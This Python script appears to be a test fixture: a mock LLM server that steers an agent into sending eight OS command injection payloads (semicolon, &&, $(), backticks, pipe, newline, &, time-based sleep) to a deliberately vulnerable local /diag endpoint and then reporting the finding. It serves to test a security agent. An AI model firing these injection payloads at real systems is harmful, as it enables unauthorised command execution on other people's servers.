#!/usr/bin/env python3
"""Mock LLM server driving the Claude-authored agent_core.py ReAct loop
through 8 distinct OS command injection (cmdi) patterns against /diag, then
a single aggregate report_finding.

Target: vulnerable_app.py's /diag endpoint, which runs
    subprocess.run(f"echo Checking: {host}", shell=True, ...)
so shell metacharacters in the `host` query parameter break out of the
intended single `echo` command.

All 8 payloads were verified against vulnerable_app.py (via the agent's own
requests.get(..., params={"host": payload})) before being scripted here. The
shell metacharacters are URL-encoded in transit by requests and decoded back
by Werkzeug, so they reach the shell intact:

  1. chain_semicolon            : localhost; whoami   -> 200, "Checking: localhost\nroot"
  2. chain_and                  : localhost && whoami -> 200, same
  3. command_substitution_dollar: $(whoami)           -> 200, "Checking: root" (no separator needed)
  4. command_substitution_backtick: `whoami`          -> 200, same
  5. pipe_chain                 : localhost | whoami  -> 200, "root" (echo piped into whoami)
  6. newline_injection          : localhost\nwhoami   -> 200, second command runs (raw newline, %0a)
  7. background_ampersand       : localhost & whoami  -> 200, same
  8. time_based_blind           : $(sleep 2)          -> 200, but ~2.0s vs ~0.007s baseline

report_finding's evidence is built entirely from the 8 real tool_result
messages the agent sent back, never hard-coded.
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PATTERNS = [
    ("chain_semicolon", "localhost; whoami"),
    ("chain_and", "localhost && whoami"),
    ("command_substitution_dollar", "$(whoami)"),
    ("command_substitution_backtick", "`whoami`"),
    ("pipe_chain", "localhost | whoami"),
    ("newline_injection", "localhost\nwhoami"),
    ("background_ampersand", "localhost & whoami"),
    ("time_based_blind", "$(sleep 2)"),
]


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        req = json.loads(self.rfile.read(length))
        messages = req.get("messages", [])
        turns_with_tools = sum(
            1 for m in messages if m.get("role") == "assistant" and m.get("tool_calls")
        )

        if turns_with_tools < len(PATTERNS):
            label, payload = PATTERNS[turns_with_tools]
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": f"call_{turns_with_tools + 1}",
                    "type": "function",
                    "function": {
                        "name": "http_request",
                        "arguments": json.dumps({
                            "method": "GET",
                            "path": "/diag",
                            "params": {"host": payload},
                        }),
                    },
                }],
            }
        else:
            tool_results = [m for m in messages if m.get("role") == "tool"]
            lines = []
            for (label, payload), tm in zip(PATTERNS, tool_results):
                try:
                    parsed = json.loads(tm.get("content", "{}"))
                    status = parsed.get("status_code")
                    body_excerpt = parsed.get("body_excerpt", "")[:160]
                except Exception:
                    status, body_excerpt = None, str(tm.get("content"))
                lines.append(f"[{label}] payload={payload!r} -> HTTP {status}: {body_excerpt!r}")
            evidence = "\n".join(lines)
            message = {
                "role": "assistant",
                "content": None,
                "tool_calls": [{
                    "id": "call_final",
                    "type": "function",
                    "function": {
                        "name": "report_finding",
                        "arguments": json.dumps({
                            "title": "OS command injection in /diag — 8 payload patterns confirmed",
                            "severity": "CRITICAL",
                            "evidence": evidence,
                        }),
                    },
                }],
            }

        resp = {
            "id": "mock-1",
            "object": "chat.completion",
            "choices": [{"index": 0, "message": message, "finish_reason": "tool_calls"}],
        }
        data = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    server = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    print(f"mock_llm_server_cmdi listening on 127.0.0.1:{port}")
    server.serve_forever()
